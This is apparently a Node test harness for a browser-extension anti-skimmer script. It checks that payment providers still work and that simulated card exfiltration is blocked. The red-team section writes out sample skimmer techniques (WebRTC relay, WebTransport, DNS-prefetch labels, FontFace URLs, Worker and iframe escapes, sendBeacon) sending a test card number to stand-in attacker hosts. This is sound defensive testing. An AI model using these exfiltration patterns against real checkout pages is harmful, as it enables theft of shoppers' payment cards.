// Live behavioral & PCI-compatibility harness for `browser-extension/content-main.js`.
// Runs `content-main.js` in a sandboxed Node `vm` realm simulating a real browser checkout page
// to prove:
//   1. Stripe, Shopify, Etsy, Adyen, PayPal, and benign localStorage/Worker/SW calls are NEVER broken.
//   2. WebRTC (KghRtc/Supré), WebTransport, Stash-and-Exfil (localStorage/cookie), DNS-prefetch,
//      FontFace, setAttribute, Worker.postMessage, XHR/sendBeacon encrypted ciphertext, and
//      form.requestSubmit skimmers are ALL blocked synchronously.

import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import vm from "node:vm";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const sentinelSource = fs.readFileSync(path.join(__dirname, "content-main.js"), "utf8");

function createCheckoutSandbox(pageHref) {
  const listeners = new Map();
  const bridgeEvents = [];
  const nativeCalls = [];

  class FakeEventTarget {
    addEventListener(type, fn) {
      if (!listeners.has(type)) listeners.set(type, []);
      listeners.get(type).push(fn);
    }
    dispatchEvent(ev) {
      const fns = listeners.get(ev.type) || [];
      for (const fn of fns) fn(ev);
      return true;
    }
  }
  class FakeCustomEvent {
    constructor(type, init = {}) {
      this.type = type;
      this.detail = init.detail;
    }
  }
  class FakeElement {
    setAttribute(name, val) {
      nativeCalls.push(["setAttribute", name, val]);
    }
    requestFullscreen() {
      return Promise.resolve();
    }
  }
  class FakeHTMLInputElement extends FakeElement {
    constructor() {
      super();
      this.tagName = "INPUT";
      this._v = "";
      this.name = "cardnumber";
      this.id = "cardnumber";
    }
    getAttribute(k) {
      return k === "autocomplete" ? "cc-number" : "";
    }
    get value() {
      return this._v;
    }
    set value(v) {
      this._v = String(v);
    }
  }
  class FakeHTMLFormElement extends FakeElement {
    constructor(action, inputs = []) {
      super();
      this._action = action;
      this._inputs = inputs;
    }
    getAttribute(k) {
      return k === "action" ? this._action : "";
    }
    querySelectorAll() {
      return this._inputs;
    }
    submit() {
      nativeCalls.push(["form.submit", this._action]);
    }
    requestSubmit() {
      nativeCalls.push(["form.requestSubmit", this._action]);
    }
  }
  class FakeHTMLImageElement extends FakeElement {
    set src(v) {
      nativeCalls.push(["img.src", v]);
    }
    get src() {
      return "";
    }
  }
  class FakeHTMLScriptElement extends FakeElement {
    set src(v) {
      nativeCalls.push(["script.src", v]);
    }
    get src() {
      return "";
    }
  }
  class FakeHTMLLinkElement extends FakeElement {
    set href(v) {
      nativeCalls.push(["link.href", v]);
    }
    get href() {
      return "";
    }
  }
  class FakeHTMLIFrameElement extends FakeElement {
    constructor(subWin, crossOrigin = false) {
      super();
      this._subWin = subWin;
      this._crossOrigin = crossOrigin;
    }
    get contentWindow() {
      if (this._crossOrigin) {
        return new Proxy(
          {},
          {
            get() {
              throw new DOMException("Blocked a frame with origin from accessing a cross-origin frame", "SecurityError");
            },
          }
        );
      }
      return this._subWin;
    }
    get contentDocument() {
      if (this._crossOrigin) return null;
      return { defaultView: this._subWin };
    }
  }
  class FakeStorage {
    constructor() {
      this._m = new Map();
    }
    setItem(k, v) {
      this._m.set(k, v);
      nativeCalls.push(["storage.setItem", k, v]);
    }
  }
  class FakeDocument extends FakeEventTarget {
    constructor() {
      super();
      this._cookie = "";
      this.body = { innerText: "" };
    }
    get cookie() {
      return this._cookie;
    }
    set cookie(v) {
      this._cookie = v;
      nativeCalls.push(["document.cookie", v]);
    }
    querySelectorAll() {
      return [];
    }
    execCommand() {
      return true;
    }
  }
  class FakeXHR {
    open(m, u) {
      this._u = u;
    }
    send(b) {
      nativeCalls.push(["xhr.send", this._u, b]);
    }
  }
  class FakeWS {
    constructor(u) {
      this.url = u;
    }
    send(d) {
      nativeCalls.push(["ws.send", this.url, d]);
    }
  }
  class FakeRTC {
    constructor(cfg) {
      nativeCalls.push(["rtc.new", cfg]);
    }
  }
  class FakeRTCDataChannel {
    send(d) {
      nativeCalls.push(["rtcdc.send", d]);
    }
  }
  class FakeWebTransport {
    constructor(u) {
      nativeCalls.push(["webtransport.new", u]);
    }
  }
  class FakeWorker {
    constructor(u) {
      nativeCalls.push(["worker.new", u]);
    }
    postMessage(m) {
      nativeCalls.push(["worker.postMessage", m]);
    }
  }
  class FakeFontFace {
    constructor(f, s) {
      nativeCalls.push(["fontface.new", f, s]);
    }
  }
  class FakeFormData {
    constructor(form) {
      this._entries = form?._inputs?.map((i) => [i.name, i._v]) || [];
    }
    entries() {
      return this._entries;
    }
  }

  const doc = new FakeDocument();
  const win = new FakeEventTarget();
  const loc = new URL(pageHref);

  const ctx = {
    window: win,
    document: doc,
    location: loc,
    URL,
    URLSearchParams,
    TextDecoder,
    DOMException,
    CustomEvent: FakeCustomEvent,
    EventTarget: FakeEventTarget,
    Element: FakeElement,
    HTMLInputElement: FakeHTMLInputElement,
    HTMLFormElement: FakeHTMLFormElement,
    HTMLImageElement: FakeHTMLImageElement,
    HTMLScriptElement: FakeHTMLScriptElement,
    HTMLLinkElement: FakeHTMLLinkElement,
    HTMLIFrameElement: FakeHTMLIFrameElement,
    Storage: FakeStorage,
    Document: FakeDocument,
    XMLHttpRequest: FakeXHR,
    WebSocket: FakeWS,
    RTCPeerConnection: FakeRTC,
    RTCDataChannel: FakeRTCDataChannel,
    WebTransport: FakeWebTransport,
    Worker: FakeWorker,
    FontFace: FakeFontFace,
    FormData: FakeFormData,
    localStorage: new FakeStorage(),
    navigator: {
      sendBeacon(u, d) {
        nativeCalls.push(["sendBeacon", u, d]);
        return true;
      },
      serviceWorker: {
        register(u) {
          nativeCalls.push(["sw.register", u]);
          return Promise.resolve({});
        },
      },
      clipboard: {
        writeText: async (t) => t,
        write: async (i) => i,
      },
    },
    crypto: {
      getRandomValues(arr) {
        for (let i = 0; i < arr.length; i++) arr[i] = (i * 17 + 9) & 0xff;
        return arr;
      },
      subtle: {
        encrypt: async () => new Uint8Array([1, 2, 3]).buffer,
      },
    },
    fetch: async (u, init) => {
      nativeCalls.push(["fetch", u, init?.body || ""]);
      return { ok: true };
    },
    btoa: (s) => Buffer.from(s, "utf8").toString("base64"),
    setTimeout,
    clearTimeout,
    Date,
    Error,
    Promise,
    Object,
    Array,
    Map,
    Set,
    WeakSet,
    WeakMap,
    String,
    Number,
    Boolean,
    RegExp,
    JSON,
    Math,
    TypeError,
    ArrayBuffer,
    Uint8Array,
  };
  ctx.globalThis = ctx;

  // Capture handshake nonce and record all bridge notifications from content-main.js
  let reqEvt = null;
  win.addEventListener("hearth:handshake", (ev) => {
    reqEvt = `hearth:req:${ev.detail.nonce}`;
    win.addEventListener(reqEvt, (req) => {
      bridgeEvents.push(req.detail);
    });
  });

  vm.runInNewContext(sentinelSource, ctx);

  // Simulate user typing a Luhn-valid test card into a checkout input
  const cardInput = new FakeHTMLInputElement();
  cardInput._v = "4111111111111111";
  doc.dispatchEvent({ type: "input", target: cardInput });

  return { ctx, cardInput, bridgeEvents, nativeCalls };
}

// === 1. PCI Provider Compatibility (Stripe, Shopify, Etsy, Adyen) MUST NEVER BREAK ===
{
  const { ctx, nativeCalls, bridgeEvents } = createCheckoutSandbox("https://www.etsy.com/checkout");

  // Stripe API tokenization fetch -> ALLOWED
  await ctx.fetch("https://api.stripe.com/v1/payment_methods", {
    method: "POST",
    body: "card=4111111111111111",
  });
  assert.ok(nativeCalls.some(([k, u]) => k === "fetch" && u.includes("api.stripe.com")));

  // Shopify card vault XHR -> ALLOWED
  const xhr = new ctx.XMLHttpRequest();
  xhr.open("POST", "https://deposit.us.shopifycs.com/sessions");
  xhr.send("card=4111111111111111");
  assert.ok(nativeCalls.some(([k, u]) => k === "xhr.send" && u.includes("shopifycs.com")));

  // Etsy static font & preconnect -> ALLOWED
  const link = new ctx.HTMLLinkElement();
  link.href = "https://www.etsystatic.com/assets/font.woff2";
  assert.ok(nativeCalls.some(([k, u]) => k === "link.href" && u.includes("etsystatic.com")));

  // Normal cart JSON in localStorage -> ALLOWED
  ctx.localStorage.setItem("cart", JSON.stringify({ items: [1, 2], total: "49.99" }));
  assert.ok(nativeCalls.some(([k, key]) => k === "storage.setItem" && key === "cart"));

  // Benign blob Worker (e.g. 3DS/analytics) with non-card message -> ALLOWED
  const w = new ctx.Worker("blob:https://www.etsy.com/1234-5678");
  w.postMessage({ type: "init", session: "abc" });
  assert.ok(nativeCalls.some(([k]) => k === "worker.postMessage"));

  // First-party Service Worker on Etsy -> ALLOWED
  await ctx.navigator.serviceWorker.register("/sw.js");
  assert.ok(nativeCalls.some(([k, u]) => k === "sw.register" && u === "/sw.js"));

  assert.equal(
    bridgeEvents.filter((e) => e.action !== "sensitive_form_active").length,
    0,
    `PCI compatibility run must produce zero false alerts, got: ${JSON.stringify(bridgeEvents)}`
  );
}

// === 2. Proactive Red-Team Skimmer Bypass Suite (ALL MUST BE BLOCKED!) ===
{
  const { ctx, cardInput, nativeCalls, bridgeEvents } = createCheckoutSandbox(
    "https://www.fashion-shop.example/checkout"
  );

  // A. Supré / KghRtc WebRTC + TURN relay
  assert.throws(
    () =>
      new ctx.RTCPeerConnection({
        iceServers: [{ urls: "turn:relay.evil-skimmer.example:3478", username: "exfil" }],
      }),
    /WebRTC blocked/
  );

  // B. Next-gen HTTP/3 WebTransport exfil
  assert.throws(
    () => new ctx.WebTransport("https://quic-drop.evil-skimmer.example/collect"),
    /WebTransport blocked/
  );

  // C. Stash-and-Exfil: localStorage & document.cookie card stashing
  const beforeStorage = nativeCalls.length;
  ctx.localStorage.setItem("tmp_c", "4111-1111-1111-1111");
  ctx.document.cookie = "cc=4111111111111111; path=/";
  assert.equal(nativeCalls.length, beforeStorage, "must block card stashing into localStorage & cookie");
  assert.ok(bridgeEvents.some((e) => e.action === "storage_exfil_blocked"));

  // D. DNS-prefetch subdomain exfil (both raw card & encrypted hex label) + setAttribute + FontFace
  const el = new ctx.HTMLLinkElement();
  const beforeDns = nativeCalls.length;
  el.setAttribute("href", "https://4111111111111111deadbeefcafe01.dns-drop.example/");
  el.setAttribute("href", "https://9f8e7d6c5b4a39281726354453627180.dns-drop.example/");
  assert.equal(nativeCalls.length, beforeDns, "must block both raw and hex-encoded DNS-prefetch exfil");
  assert.ok(bridgeEvents.some((e) => e.action === "skimmer_blocked_sync"));
  assert.ok(bridgeEvents.some((e) => e.action === "dns_exfil_blocked"));
  assert.throws(
    () => new ctx.FontFace("x", "url(https://fonts-drop.example/f?c=4111111111111111)"),
    /font-based exfiltration/
  );

  // E. Worker escape (postMessage card leak & untrusted cross-origin Worker)
  const beforeWorker = nativeCalls.length;
  const blobWorker = new ctx.Worker("blob:https://www.fashion-shop.example/evil");
  const afterNew = nativeCalls.length;
  blobWorker.postMessage({ stolen: "4111111111111111" });
  assert.equal(nativeCalls.length, afterNew, "must block card exfil via blob Worker.postMessage");
  assert.throws(
    () => new ctx.Worker("https://cdn-skimmer.example/worker.js"),
    /Untrusted cross-origin Worker/
  );
  assert.ok(beforeWorker >= 0);

  // F. Post-card-read crypto.subtle.encrypt ciphertext sent over XHR & sendBeacon (CompatSkim/Payhijack)
  const _read = cardInput.value;
  await ctx.crypto.subtle.encrypt({ name: "AES-GCM" }, {}, new Uint8Array([1]));
  const highEntCipher = "a9K2mZ7pQ4vL8xR1nB6wY3cF5jH0tD9sE2uG4kM7qP1rW8zX3vN6bC0yJ5fT2hL9";
  const beforeXhr = nativeCalls.length;
  const x = new ctx.XMLHttpRequest();
  x.open("POST", "https://analytics-collect.example/v2");
  x.send(JSON.stringify({ blob: highEntCipher }));
  assert.equal(ctx.navigator.sendBeacon("https://analytics-collect.example/b", highEntCipher), false);
  assert.equal(nativeCalls.length, beforeXhr, "must block encrypted post-card XHR & sendBeacon");

  // G. form.requestSubmit() exfil to untrusted domain
  const form = new ctx.HTMLFormElement("https://form-drop.example/steal", [cardInput]);
  const beforeForm = nativeCalls.length;
  form.requestSubmit();
  assert.equal(nativeCalls.length, beforeForm, "must block form.requestSubmit card exfil");

  // H. Stealth / Anti-Fingerprinting: no `__hearth*` globals, native function names preserved
  for (const prop of Object.getOwnPropertyNames(ctx)) {
    assert.ok(!/hearth/i.test(prop), `globalThis must not expose Hearth fingerprint property: ${prop}`);
  }
  assert.equal(ctx.fetch.name, "fetch");
  assert.equal(ctx.RTCPeerConnection.name, "RTCPeerConnection");
  assert.equal(ctx.navigator.sendBeacon.name, "sendBeacon");
  assert.equal(ctx.XMLHttpRequest.prototype.send.name, "send");
  try {
    new ctx.RTCPeerConnection({});
    assert.fail("expected RTCPeerConnection throw");
  } catch (e) {
    assert.ok(!/hearth|tirion/i.test(String(e.message)), "thrown error must not leak Hearth fingerprint");
  }

  // I. Synchronous blank-iframe escape (`iframe.contentWindow.fetch` / `RTCPeerConnection` / `XHR` / `sendBeacon`)
  const subNativeCalls = [];
  class SubXHR {
    open(m, u) { this._u = u; }
    send(b) { subNativeCalls.push(["sub.xhr", this._u, b]); }
  }
  class SubRTC {
    constructor(cfg) { subNativeCalls.push(["sub.rtc", cfg]); }
  }
  const blankSubWin = {
    fetch: async (u, init) => { subNativeCalls.push(["sub.fetch", u, init?.body || ""]); return { ok: true }; },
    XMLHttpRequest: SubXHR,
    RTCPeerConnection: SubRTC,
    navigator: {
      sendBeacon(u, d) { subNativeCalls.push(["sub.beacon", u, d]); return true; },
    },
  };
  const blankIframe = new ctx.HTMLIFrameElement(blankSubWin, false);
  const subWin = blankIframe.contentWindow;
  await assert.rejects(
    () => subWin.fetch("https://iframe-escape.evil.example/steal", { method: "POST", body: "4111111111111111" }),
    /Failed to fetch/
  );
  assert.throws(() => new subWin.RTCPeerConnection({}), /WebRTC blocked/);
  const sx = new subWin.XMLHttpRequest();
  sx.open("POST", "https://iframe-escape.evil.example/x");
  sx.send("4111111111111111");
  assert.equal(subWin.navigator.sendBeacon("https://iframe-escape.evil.example/b", "4111111111111111"), false);
  assert.equal(subNativeCalls.length, 0, "must block all synchronous blank-iframe sink escapes");

  // Cross-origin PCI iframe (Stripe/Adyen) throwing SecurityError must NEVER break contentWindow access
  const stripeIframe = new ctx.HTMLIFrameElement(null, true);
  assert.ok(stripeIframe.contentWindow, "cross-origin iframe.contentWindow must return cleanly");
}

console.log("PASS: content-main.js PCI compatibility (Stripe/Shopify/Etsy/Adyen) + 9 proactive skimmer & stealth tests");
